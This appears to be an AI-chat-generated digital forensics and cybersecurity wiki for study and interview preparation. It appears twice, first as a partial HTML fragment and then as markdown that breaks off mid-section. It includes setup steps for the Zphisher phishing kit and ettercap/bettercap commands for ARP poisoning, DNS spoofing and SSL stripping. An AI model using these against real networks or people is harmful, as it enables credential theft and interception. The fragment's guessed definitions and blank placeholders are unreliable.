<html>
<body>
<!--StartFragment--><html><head></head><body><h1>🔍 Digital Forensics &amp; Cybersecurity Wiki</h1>
<p>A comprehensive wiki-style reference guide covering <strong>Digital Forensics (DF)</strong>, <strong>Cyber Forensics (CF)</strong>, and essential cybersecurity concepts with detailed explanations, examples, and practical applications.</p>
<h2>📋 Table of Contents</h2>
<ul>
<li><a href="https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-basic-concepts">📘 Basic Concepts</a></li>
<li><a href="https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-chain-of-custody-coc">🔗 Chain of Custody (CoC)</a></li>
<li><a href="https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#%EF%B8%8F-security-vs-privacy">🛡️ Security vs Privacy</a></li>
<li><a href="https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-threat-types--attack-vectors">🎭 Threat Types &amp; Attack Vectors</a></li>
<li><a href="https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#%EF%B8%8F-forensics-tools--techniques">🛠️ Forensics Tools &amp; Techniques</a></li>
<li><a href="https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-malware-analysis">🦠 Malware Analysis</a></li>
<li><a href="https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-data-acquisition">💾 Data Acquisition</a></li>
<li><a href="https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-forensic-lifecycle">🔄 Forensic Lifecycle</a></li>
<li><a href="https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-stride-framework">🚨 STRIDE Framework</a></li>
<li><a href="https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-essential-tools-list">🧰 Essential Tools List</a></li>
<li><a href="https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#%EF%B8%8F-windows-security--authentication">🖥️ Windows Security &amp; Authentication</a></li>
<li><a href="https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-anti-forensics-techniques">🕵️ Anti-Forensics Techniques</a></li>
<li><a href="https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-email-headers">📧 Email Headers</a></li>
<li><a href="https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-linux-file-systems">💾 Linux File Systems</a></li>
<li><a href="https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#%EF%B8%8F-windows-registry--forensics-artifacts">🗂️ Windows Registry &amp; Forensics Artifacts</a></li>
<li><a href="https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-cmd-vs-powershell">💻 CMD vs PowerShell</a></li>
<li><a href="https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-windows-activity-monitoring">📊 Windows Activity Monitoring</a></li>
<li><a href="https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-system-internals--memory-concepts">💻 System Internals &amp; Memory Concepts</a></li>
<li><a href="https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-lua-programming-language">🐍 Lua Programming Language</a></li>
<li><a href="https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-advanced-attack-tools">🔧 Advanced Attack Tools</a></li>
<li><a href="https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-mobile-forensics">📱 Mobile Forensics</a></li>
<li><a href="https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-network-forensics">🌐 Network Forensics</a></li>
<li><a href="https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-enterprise-security">🏢 Enterprise Security</a></li>
<li><a href="https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-soc-operations">🎯 SOC Operations</a></li>
<li><a href="https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-dfir-interview-preparation">🔍 DFIR Interview Preparation</a></li>
<li><a href="https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-additional-resources">📚 Additional Resources</a></li>
</ul>
<hr>
<h2>📘 Basic Concepts</h2>
<h3>🆚 Digital Forensics (DF) vs Cyber Forensics (CF)</h3>
<p><strong>Digital Forensics (DF):</strong></p>
<ul>
<li><strong>Definition:</strong> Scientific process of identifying, preserving, analyzing, and presenting digital evidence from any digital device</li>
<li><strong>Scope:</strong> Computers, smartphones, tablets, IoT devices, storage media, gaming consoles</li>
<li><strong>Applications:</strong> Criminal investigations, civil litigation, corporate incidents, insurance claims</li>
<li><strong>Example:</strong> Recovering deleted photos from a suspect's phone in a criminal case</li>
</ul>
<p><strong>Cyber Forensics (CF):</strong></p>
<ul>
<li><strong>Definition:</strong> Specialized branch focusing specifically on cybercrime and network-based incidents</li>
<li><strong>Scope:</strong> Network traffic, server logs, cloud services, online communications, cyber attacks</li>
<li><strong>Applications:</strong> Data breaches, hacking incidents, online fraud, cyber terrorism</li>
<li><strong>Example:</strong> Analyzing network logs to trace the source of a ransomware attack</li>
</ul>

Aspect | Digital Forensics (DF) | Cyber Forensics (CF)
-- | -- | --
📜 Scope | All digital devices | Network & cybercrime focus
📂 Evidence | Files, metadata, system artifacts | Network logs, traffic analysis
🎯 Use Cases | Broad investigations | Cyber-specific incidents
⚡ Timeline | Can be historical | Often real-time analysis


<p><strong>4. RAM Dump Methods (FTK Imager)</strong></p>
<ul>
<li>Method 1: FTK Imager GUI capture</li>
<li>Method 2: Command-line capture</li>
<li>Method 3: Remote memory capture (FTK Enterprise)</li>
</ul>
<p><strong>5. RAM Dump Analysis (Volatility 3)</strong></p>
<pre><code class="language-bash"># Essential commands for interviews
vol.py -f memory.dmp windows.info      # System info
vol.py -f memory.dmp windows.pslist    # Process list
vol.py -f memory.dmp windows.pstree    # Process hierarchy
vol.py -f memory.dmp windows.netscan   # Network connections
vol.py -f memory.dmp windows.cmdline   # Commands executed
</code></pre>
<p><strong>6. Static vs Dynamic Analysis</strong></p>
<ul>
<li>
<p><strong>Static (Structure-based):</strong></p>
<ul>
<li>Source code analysis</li>
<li>API calls inspection</li>
<li>Library analysis</li>
<li>Tools: Ghidra, IDA Pro</li>
</ul>
</li>
<li>
<p><strong>Dynamic (Behavior-based):</strong></p>
<ul>
<li>Network analysis</li>
<li>Sandbox execution</li>
<li>API monitoring</li>
<li>Tools: Cuckoo, OllyDbg</li>
</ul>
</li>
</ul>
<p><strong>7. RT Facts (Artifacts)</strong></p>
<ul>
<li>RT likely means "Runtime Artifacts" or key forensic artifacts</li>
<li>Common artifacts: registry keys, prefetch, event logs, timeline data</li>
</ul>
<p><strong>8. Timeline Analysis</strong></p>
<ul>
<li>Chronological event reconstruction</li>
<li>Correlating multiple data sources</li>
<li>MAC times (Modified, Accessed, Changed)</li>
<li>Super timeline creation (Plaso)</li>
</ul>
<p><strong>9. ShellBags</strong></p>
<ul>
<li>Track folder access history</li>
<li>Persist after deletion</li>
<li>Registry location: <code>HKCU\Software\Microsoft\Windows\Shell</code></li>
<li>Show remote folder access</li>
</ul>
<p><strong>10. [Question Blank - Fill Based on Interview Context]</strong></p>
<p><strong>11. NTFS (New Technology File System)</strong></p>
<ul>
<li>Default Windows file system</li>
<li>Features: permissions, encryption, journaling, compression</li>
<li>Master File Table (MFT) – Critical for forensics</li>
<li>Alternate Data Streams (ADS) – Data hiding</li>
</ul>
<p><strong>12. Creating Forensic Images</strong></p>
<ul>
<li><strong>FTK Imager</strong> – GUI tool</li>
<li><strong>dd</strong> – <code>dd if=/dev/sda of=image.dd bs=4M</code></li>
<li><strong>Guymager</strong> – Linux GUI imaging</li>
<li><strong>Verification:</strong> Hash comparison (MD5/SHA256)</li>
</ul>
<h3>📁 File System Knowledge</h3>
<p><strong>Android File Systems:</strong></p>
<ul>
<li>ext4 (most common for userdata)</li>
<li>F2FS (Flash-Friendly File System)</li>
<li>YAFFS2 (older devices)</li>
</ul>
<p><strong>Mac File Systems:</strong></p>
<ul>
<li>APFS (current default)</li>
<li>HFS+ (legacy)</li>
<li>Case-sensitive variants</li>
</ul>
<p><strong>iOS File Systems:</strong></p>
<ul>
<li>APFS (iOS 10.3+)</li>
<li>HFS+ (older iOS versions)</li>
</ul>
<h3>🗝️ Registry Analysis</h3>
<p><strong>What is Windows Registry?</strong></p>
<ul>
<li>Hierarchical database of Windows settings</li>
<li>Stores user/system configurations</li>
<li>Critical for forensics investigations</li>
</ul>
<p><strong>Class Information:</strong></p>
<ul>
<li>Registry key classes</li>
<li>CLSID (Class Identifier) for COM objects</li>
<li>ShellBags class data</li>
</ul>
<p><strong>Registry Analysis Tools:</strong></p>
<ul>
<li>Registry Explorer (Eric Zimmerman)</li>
<li>RegRipper</li>
<li>Registry Decoder</li>
</ul>
<h3>📸 EXIF Data</h3>
<p><strong>What is EXIF?</strong></p>
<ul>
<li>Exchangeable Image File Format</li>
<li>Metadata embedded in images</li>
<li>Contains: GPS, camera settings, timestamps, device info</li>
</ul>
<p><strong>Extraction Tool:</strong></p>
<ul>
<li><strong>EXIFtool</strong> – <a href="https://exiftool.org/">Download</a></li>
</ul>
<pre><code class="language-bash">exiftool image.jpg               # View all EXIF
exiftool -GPS* image.jpg         # GPS data only
exiftool -all= image.jpg         # Remove all metadata
</code></pre>
<h3>🦠 Malware Knowledge</h3>
<p><strong>Malware Types:</strong></p>
<ul>
<li><strong>Trojan</strong> – Disguised malware</li>
<li><strong>Keylogger</strong> – Records keystrokes</li>
<li><strong>Cryptominer</strong> – Uses resources for mining</li>
<li><strong>Ransomware</strong> – Encrypts files for ransom</li>
<li><strong>RAT</strong> – Remote Access Trojan</li>
</ul>
<p><strong>Document-Based Malware:</strong></p>
<ul>
<li>Malicious macros in Office docs</li>
<li>PDF exploits</li>
<li>Tools: oletools, pdfid, pdf-parser</li>
</ul>
<h3>🔧 Forensic Tools Knowledge</h3>
<p><strong>OS Forensics Tools:</strong></p>
<ul>
<li><strong>Oxygen Forensics</strong> – Mobile/computer forensics</li>
<li><strong>ADB</strong> – Android Debug Bridge</li>
<li><strong>Belkasoft Evidence Center</strong> – Multi-platform forensics</li>
<li><strong>Magnet AXIOM</strong> – Digital investigation platform</li>
</ul>
<p><strong>Belka GPT:</strong></p>
<ul>
<li>AI-powered analysis in Belkasoft</li>
<li>Automated evidence interpretation</li>
<li>Natural language queries for forensic data</li>
</ul>
<h3>🎯 VAPT &amp; Network Engineering</h3>
<p><strong>OWASP Top 10:</strong></p>
<ul>
<li>Web application security risks</li>
<li>Essential for VAPT professionals</li>
<li>Updated regularly</li>
<li>🔗 <a href="https://owasp.org/www-project-top-ten/">OWASP Top 10</a></li>
</ul>
<p><strong>Network Engineering Basics:</strong></p>
<ul>
<li>All network protocols (TCP/IP, DNS, DHCP, etc.)</li>
<li>Firewall configuration</li>
<li>Rule creation and management</li>
<li>ACL (Access Control Lists)</li>
</ul>
<hr>
<h2>📚 Additional Resources</h2>
<h3><strong>🔗 Essential Cybersecurity Resources:</strong></h3>
<p><strong>MITRE ATT&amp;CK Framework</strong></p>
<ul>
<li><strong>URL:</strong> https://attack.mitre.org/</li>
<li><strong>Purpose:</strong> Comprehensive knowledge base of adversary tactics and techniques</li>
<li><strong>Use Cases:</strong> Threat modeling, detection development, incident response</li>
<li><strong>Features:</strong> Technique descriptions, mitigation strategies, detection methods</li>
</ul>
<p><strong>NIST Cybersecurity Framework</strong></p>
<ul>
<li><strong>URL:</strong> https://www.nist.gov/cyberframework</li>
<li><strong>Purpose:</strong> Risk-based approach to cybersecurity management</li>
<li><strong>Framework Functions:</strong> Identify, Protect, Detect, Respond, Recover</li>
<li><strong>Applications:</strong> Organizational cybersecurity program development</li>
</ul>
<p><strong>SANS Digital Forensics &amp; Incident Response (DFIR)</strong></p>
<ul>
<li><strong>URL:</strong> https://www.sans.org/cyber-aces/</li>
<li><strong>Purpose:</strong> Training and certification in digital forensics</li>
<li><strong>Courses:</strong> FOR508, FOR610, FOR572, FOR585</li>
<li><strong>Resources:</strong> Cheat sheets, tools, methodologies</li>
</ul>
<p><strong>CISA (Cybersecurity and Infrastructure Security Agency)</strong></p>
<ul>
<li><strong>URL:</strong> https://www.cisa.gov/</li>
<li><strong>Purpose:</strong> National cybersecurity guidance and alerts</li>
<li><strong>Resources:</strong> Vulnerability advisories, best practices, incident reporting</li>
<li><strong>Tools:</strong> Known Exploited Vulnerabilities Catalog</li>
</ul>
<p><strong>Hacking Articles</strong></p>
<ul>
<li><strong>URL:</strong> https://www.hackingarticles.in/</li>
<li><strong>Content:</strong> Comprehensive penetration testing tutorials</li>
<li><strong>Topics:</strong> Web application security, privilege escalation, forensics</li>
<li><strong>Value:</strong> Step-by-step attack demonstrations and defensive techniques</li>
</ul>
<p><strong>REMnux Malware Analysis Distribution</strong></p>
<ul>
<li><strong>URL:</strong> https://remnux.org/</li>
<li><strong>Purpose:</strong> Specialized Linux distribution for malware analysis</li>
<li><strong>Tools:</strong> 100+ pre-installed analysis tools</li>
<li><strong>Documentation:</strong> Extensive guides and tutorials</li>
</ul>
<p><strong>XDA Forums</strong></p>
<ul>
<li><strong>URL:</strong> https://www.xda-developers.com/</li>
<li><strong>Purpose:</strong> Mobile forensics and Android development</li>
<li><strong>Content:</strong> Latest updates, exploits, forensic techniques</li>
<li><strong>Value:</strong> Community-driven mobile security knowledge</li>
</ul>
<h3><strong>🎓 Professional Development:</strong></h3>
<p><strong>DFIR Certifications:</strong></p>
<ul>
<li><strong>GCFE:</strong> GIAC Certified Forensic Examiner</li>
<li><strong>GCFA:</strong> GIAC Certified Forensic Analyst</li>
<li><strong>GCTI:</strong> GIAC Cyber Threat Intelligence</li>
<li><strong>EnCE:</strong> EnCase Certified Examiner</li>
</ul>
<p><strong>SOC Operations:</strong></p>
<ul>
<li><strong>GCIH:</strong> GIAC Certified Incident Handler</li>
<li><strong>CySA+:</strong> CompTIA Cybersecurity Analyst</li>
<li><strong>Security+:</strong> CompTIA Security+</li>
</ul>
<p><strong>VAPT:</strong></p>
<ul>
<li><strong>OSCP:</strong> Offensive Security Certified Professional</li>
<li><strong>CEH:</strong> Certified Ethical Hacker</li>
<li><strong>eWPT:</strong> eLearnSecurity Web Penetration Tester</li>
</ul>
<p><strong>Online Training Platforms:</strong></p>
<ul>
<li><strong>Cybrary:</strong> Free cybersecurity training</li>
<li><strong>Pluralsight:</strong> Technology skill development</li>
<li><strong>TryHackMe:</strong> Gamified cybersecurity learning</li>
<li><strong>HackTheBox:</strong> Penetration testing labs</li>
</ul>
<p><strong>Practice Environments:</strong></p>
<ul>
<li><strong>VulnHub:</strong> Vulnerable VMs for practice</li>
<li><strong>TryHackMe:</strong> Gamified learning</li>
<li><strong>HackTheBox:</strong> CTF challenges</li>
<li><strong>OverTheWire:</strong> Wargames</li>
</ul>
<hr>
<p><strong>⚠️ Legal Disclaimer:</strong>
This wiki is intended for <strong>educational purposes only</strong>. All tools, techniques, and examples should only be used on systems you own or have explicit written permission to test. Unauthorized use of these techniques may violate local, state, and federal laws. Always follow responsible disclosure practices and obtain proper authorization before conducting any security testing.</p>
<p><strong>📜 License:</strong> This content is provided under the MIT License for educational and research purposes.</p>
<p><strong>🔄 Last Updated:</strong> December 2024</p>
<hr>
<p><strong>🎓 Continuous Learning:</strong></p>
<ul>
<li>Stay updated with latest CVEs</li>
<li>Practice in legal lab environments</li>
<li>Join security communities</li>
<li>Contribute to open-source tools</li>
<li>Maintain ethical standards</li>
</ul>
<hr>
<p><em>Maintained by: Cybersecurity Research Community</em></p></body></html><!--EndFragment-->
</body>
</html># 🔍 Digital Forensics & Cybersecurity Wiki

A comprehensive wiki-style reference guide covering **Digital Forensics (DF)**, **Cyber Forensics (CF)**, and essential cybersecurity concepts with detailed explanations, examples, and practical applications.

## 📋 Table of Contents

* [[📘 Basic Concepts](https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-basic-concepts)](#-basic-concepts)
* [[🔗 Chain of Custody (CoC)](https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-chain-of-custody-coc)](#-chain-of-custody-coc)
* [[🛡️ Security vs Privacy](https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#%EF%B8%8F-security-vs-privacy)](#️-security-vs-privacy)
* [[🎭 Threat Types & Attack Vectors](https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-threat-types--attack-vectors)](#-threat-types--attack-vectors)
* [[🛠️ Forensics Tools & Techniques](https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#%EF%B8%8F-forensics-tools--techniques)](#️-forensics-tools--techniques)
* [[🦠 Malware Analysis](https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-malware-analysis)](#-malware-analysis)
* [[💾 Data Acquisition](https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-data-acquisition)](#-data-acquisition)
* [[🔄 Forensic Lifecycle](https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-forensic-lifecycle)](#-forensic-lifecycle)
* [[🚨 STRIDE Framework](https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-stride-framework)](#-stride-framework)
* [[🧰 Essential Tools List](https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-essential-tools-list)](#-essential-tools-list)
* [[🖥️ Windows Security & Authentication](https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#%EF%B8%8F-windows-security--authentication)](#️-windows-security--authentication)
* [[🕵️ Anti-Forensics Techniques](https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-anti-forensics-techniques)](#-anti-forensics-techniques)
* [[📧 Email Headers](https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-email-headers)](#-email-headers)
* [[💾 Linux File Systems](https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-linux-file-systems)](#-linux-file-systems)
* [[🗂️ Windows Registry & Forensics Artifacts](https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#%EF%B8%8F-windows-registry--forensics-artifacts)](#️-windows-registry--forensics-artifacts)
* [[💻 CMD vs PowerShell](https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-cmd-vs-powershell)](#-cmd-vs-powershell)
* [[📊 Windows Activity Monitoring](https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-windows-activity-monitoring)](#-windows-activity-monitoring)
* [[💻 System Internals & Memory Concepts](https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-system-internals--memory-concepts)](#-system-internals--memory-concepts)
* [[🐍 Lua Programming Language](https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-lua-programming-language)](#-lua-programming-language)
* [[🔧 Advanced Attack Tools](https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-advanced-attack-tools)](#-advanced-attack-tools)
* [[📱 Mobile Forensics](https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-mobile-forensics)](#-mobile-forensics)
* [[🌐 Network Forensics](https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-network-forensics)](#-network-forensics)
* [[🏢 Enterprise Security](https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-enterprise-security)](#-enterprise-security)
* [[🎯 SOC Operations](https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-soc-operations)](#-soc-operations)
* [[🔍 DFIR Interview Preparation](https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-dfir-interview-preparation)](#-dfir-interview-preparation)
* [[📚 Additional Resources](https://claude.ai/chat/e4a46ff7-6539-4d7d-b015-ac3a31eb446d#-additional-resources)](#-additional-resources)

---

## 📘 Basic Concepts

### 🆚 Digital Forensics (DF) vs Cyber Forensics (CF)

**Digital Forensics (DF):**
- **Definition:** Scientific process of identifying, preserving, analyzing, and presenting digital evidence from any digital device
- **Scope:** Computers, smartphones, tablets, IoT devices, storage media, gaming consoles
- **Applications:** Criminal investigations, civil litigation, corporate incidents, insurance claims
- **Example:** Recovering deleted photos from a suspect's phone in a criminal case

**Cyber Forensics (CF):**
- **Definition:** Specialized branch focusing specifically on cybercrime and network-based incidents
- **Scope:** Network traffic, server logs, cloud services, online communications, cyber attacks
- **Applications:** Data breaches, hacking incidents, online fraud, cyber terrorism
- **Example:** Analyzing network logs to trace the source of a ransomware attack

| Aspect | Digital Forensics (DF) | Cyber Forensics (CF) |
|--------|------------------------|----------------------|
| **📜 Scope** | All digital devices | Network & cybercrime focus |
| **📂 Evidence** | Files, metadata, system artifacts | Network logs, traffic analysis |
| **🎯 Use Cases** | Broad investigations | Cyber-specific incidents |
| **⚡ Timeline** | Can be historical | Often real-time analysis |

---

## 🔗 Chain of Custody (CoC)

### **What is Chain of Custody?**
Chain of Custody is a legal concept that tracks the movement and handling of evidence from collection to court presentation. It ensures evidence integrity and admissibility in legal proceedings.

### **Why is CoC Critical?**
- **Legal Admissibility:** Without proper CoC, evidence may be rejected in court
- **Evidence Integrity:** Proves evidence hasn't been tampered with or contaminated
- **Accountability:** Creates clear responsibility trail for evidence handling

### **3️⃣ Core Principles:**

**1. 🛅 Keep in Confinement**
- **What:** Physical and logical security of evidence
- **How:** Tamper-evident bags, locked storage, access controls, climate control
- **Example:** Hard drive stored in locked evidence room with keycard access log

**2. ✍️ Non-Repudiation**
- **What:** Proving who handled evidence and when
- **How:** Digital signatures, timestamps, biometric access, detailed logs
- **Example:** Each person accessing evidence signs log with timestamp and purpose

**3. 🔒 No Tampering**
- **What:** Ensuring evidence remains unchanged
- **How:** Write blockers, cryptographic hashes, forensic imaging, sealed containers
- **Example:** Creating MD5/SHA hash of hard drive before and after analysis

### **📄 CoC Documentation Example:**

```
Evidence ID: CASE-2024-001-HD01
Item Description: Dell Laptop Hard Drive (500GB Seagate)
Case Number: 2024-CR-1234
Incident: Corporate Data Theft

Chain of Custody Log:
===================
Date/Time: 2024-01-15 09:30:00
Collected by: Detective John Smith (Badge #1234)
Location: Suspect's office, 123 Main St, Room 201
Condition: Power off, sealed in anti-static bag
Hash (MD5): 5d41402abc4b2a76b9719d911017c592

Date/Time: 2024-01-15 11:45:00
Transferred to: Forensics Lab Tech Sarah Johnson (ID #5678)
Purpose: Digital forensic analysis
Received by: [Signature] S. Johnson
Condition: Seal intact, hash verified

Date/Time: 2024-01-16 14:20:00
Analyst: Forensic Examiner Mike Davis (Cert #9876)
Action: Forensic imaging using FTK Imager
Tools Used: Write blocker, imaging workstation
Hash (Post-imaging): 5d41402abc4b2a76b9719d911017c592 [VERIFIED]
```

### **📋 Forensics Inquiry Checklist**

When conducting forensics investigations:

1. **Inventory Management**
   - Asset list with IP addresses
   - MAC addresses
   - Device types and locations

2. **Critical Device Identification**
   - Any device with business impact = critical device
   - Senior management typically decides criticality
   - Document business impact assessment

---

## 🛡️ Security vs Privacy

### **Security**
- **Definition:** Protection of assets from unauthorized access, modification, or destruction
- **Focus:** Confidentiality, Integrity, Availability (CIA Triad)
- **Examples:**
  - Firewalls blocking malicious traffic
  - Encryption protecting data in transit
  - Access controls limiting system access
  - Antivirus preventing malware infections

### **Privacy**
- **Definition:** Protection of personally identifiable information (PII) and individual rights
- **Focus:** Data minimization, consent, transparency, user control
- **Examples:**
  - GDPR compliance for EU users
  - Data anonymization techniques
  - Opt-out mechanisms for data collection
  - Right to data deletion/portability

### **Key Differences:**
- **Security:** "Is the data protected from threats?"
- **Privacy:** "Should this data be collected/used this way?"
- **Conflict Example:** Strong security might require logging user activity, but this reduces privacy

---

## 🎭 Threat Types & Attack Vectors

### 🦠 Malware Categories

**File-based Malware**
- Traditional malware stored as files on disk
- Requires file system interaction
- Easier to detect with signature-based antivirus

**File-less Malware**
- Resides in memory only
- Uses legitimate system tools (PowerShell, WMI)
- Harder to detect and investigate

**0-Click Malware**
- Requires no user interaction
- Exploits vulnerabilities automatically
- High severity threat vector

**Trojan Horse:**
- **What:** Malicious software disguised as legitimate programs
- **Behavior:** Appears harmless but performs malicious actions in background
- **Example:** Fake antivirus software that actually steals passwords
- **Detection:** Behavioral analysis, signature-based scanning

**Ransomware:**
- **What:** Encrypts victim's files and demands payment for decryption key
- **Impact:** Business disruption, data loss, financial damage
- **Famous Examples:** WannaCry, CryptoLocker, Ryuk
- **Prevention:** Regular backups, patch management, user training

**Rootkit:**
- **What:** Software designed to hide malicious activity from detection
- **Behavior:** Operates at kernel level, modifies system calls
- **Example:** Hiding processes, network connections, or files from administrators
- **Detection:** Specialized anti-rootkit tools, behavioral monitoring

**Specific Types:**
- **Keylogger** – Records keystrokes
- **Crypto Miners** – Uses resources for cryptocurrency mining
- **RAT (Remote Access Trojan)** – Remote system control

### 🎣 Phishing Attacks

**Standard Phishing:**
- **Target:** Mass distribution to random users
- **Success Rate:** Low (1-3%) but high volume
- **Example:** Generic "Your account will be suspended" emails

**Spear Phishing:**
- **Target:** Specific individuals or organizations
- **Research:** Attackers study targets' social media, company info
- **Success Rate:** Higher (10-20%) due to personalization
- **Example:** Email appearing from CEO asking finance team to transfer funds

**Whaling:**
- **Target:** High-profile executives, celebrities, politicians
- **Sophistication:** Highly crafted, professional appearance
- **Impact:** Access to sensitive corporate data, financial fraud
- **Example:** Fake legal subpoena targeting company executives

**💌 Phishing Email Analysis:**
```
From: security@bankofamerica-secure.com [SPOOFED DOMAIN]
To: victim@example.com
Subject: Urgent: Account Verification Required [URGENCY TACTIC]
Date: Mon, 15 Jan 2024 14:30:00 +0000

Dear Customer, [GENERIC GREETING]

Your account has been temporarily suspended due to suspicious activity.
To reactivate your account, please verify your information by clicking
the link below within 24 hours: [THREAT + TIME PRESSURE]

https://bankofamerica-verify.suspiciousdomain.com [MALICIOUS URL]

Thank you,
Bank of America Security Team [AUTHORITY IMPERSONATION]

Red Flags:
- Misspelled domain (bankofamerica-secure.com vs bankofamerica.com)
- Generic greeting instead of account holder name
- Urgent language creating artificial time pressure
- Suspicious URL not matching legitimate domain
- Poor grammar/formatting inconsistent with professional communications
```

### 🎭 Spoofing Techniques

**Email Spoofing:**
- **Method:** Forging email headers to appear from trusted source
- **Technical:** SMTP protocol doesn't verify sender identity
- **Detection:** SPF, DKIM, DMARC email authentication protocols
- **Example:** Email appearing from bank but originating from attacker's server

**IP Spoofing:**
- **Method:** Sending packets with forged source IP addresses
- **Purpose:** Hide attacker identity, bypass filters, DDoS amplification
- **Limitation:** Can't receive response packets (one-way communication)
- **Example:** DDoS attack using victim's IP as source to frame them

**DNS Spoofing/Poisoning:**
- **Method:** Providing false DNS responses to redirect traffic
- **Impact:** Users visiting malicious sites thinking they're legitimate
- **Techniques:** Cache poisoning, DNS hijacking, rogue DNS servers
- **Example:** facebook.com resolving to attacker's phishing site

### 🧠 Social Engineering

**Definition:** Manipulating people to divulge confidential information or perform actions that compromise security.

**Common Techniques:**

**Pretexting:**
- **Scenario:** Attacker creates false scenario to gain trust
- **Example:** "I'm from IT support, need your password to fix server issue"
- **Psychology:** Authority, urgency, helpfulness

**Tailgating/Piggybacking:**
- **Physical:** Following authorized person through secure door
- **Digital:** Using legitimate user's session or credentials
- **Example:** Holding heavy boxes while following employee through badge-controlled door

**Baiting:**
- **Method:** Offering something enticing to trigger malicious action
- **Physical:** USB drives labeled "Executive Salary Info" left in parking lot
- **Digital:** "Free movie download" containing malware
- **Psychology:** Curiosity, greed

**Quid Pro Quo:**
- **Exchange:** Offering service in return for information
- **Example:** "Free tech support" call asking for login credentials
- **Effectiveness:** Exploits reciprocity principle

---

## 🛠️ Forensics Tools & Techniques

### 🕸️ Zphisher

**What is Zphisher?**
- **Purpose:** Automated phishing tool for security testing and awareness training
- **Functionality:** Creates realistic fake login pages for popular services
- **Supported Sites:** 30+ platforms including Facebook, Google, Instagram, banking sites
- **Use Cases:** Penetration testing, security awareness training, social engineering assessments

**Installation & Usage:**
```bash
# Clone from GitHub
git clone https://github.com/htr-tech/zphisher

# Navigate to directory
cd zphisher

# Make executable
chmod +x zphisher.sh

# Run the tool
./zphisher.sh

# Follow menu prompts to select target platform
# Tool will generate phishing page and provide URL
```

**Features:**
- Automatic HTTPS/SSL support
- Multiple tunneling options (Ngrok, Cloudflared)
- Real-time credential capture
- Mobile-optimized phishing pages
- Customizable templates

**Legal Warning:** Only use for authorized testing with written permission. Unauthorized phishing is illegal.

### 💻 MITM (Man-in-the-Middle) Attacks

**What is MITM?**
A cyberattack where attacker secretly intercepts and potentially modifies communications between two parties who believe they're communicating directly.

**Ettercap:**
```bash
# ARP poisoning attack
ettercap -T -M arp:remote /192.168.1.1// /192.168.1.100//
# -T: Text interface
# -M: MITM attack type
# arp:remote: ARP poisoning with remote sniffing
# /192.168.1.1//: Gateway IP
# /192.168.1.100//: Target IP

# DNS spoofing
ettercap -T -M arp:remote /192.168.1.0/24// -P dns_spoof
```

**Bettercap:**
```bash
# Modern MITM framework
sudo bettercap -iface wlan0

# Interactive commands within bettercap
net.probe on
net.sniff on
arp.spoof on

# HTTPS traffic interception
set https.proxy.sslstrip true
https.proxy on
```

**MITM Attack Scenarios:**
1. **Wi-Fi Networks:** Rogue access points, evil twin attacks
2. **Web Traffic:** SSL stripping, certificate pinning bypass
3. **Email:** SMTP/POP3/IMAP interception
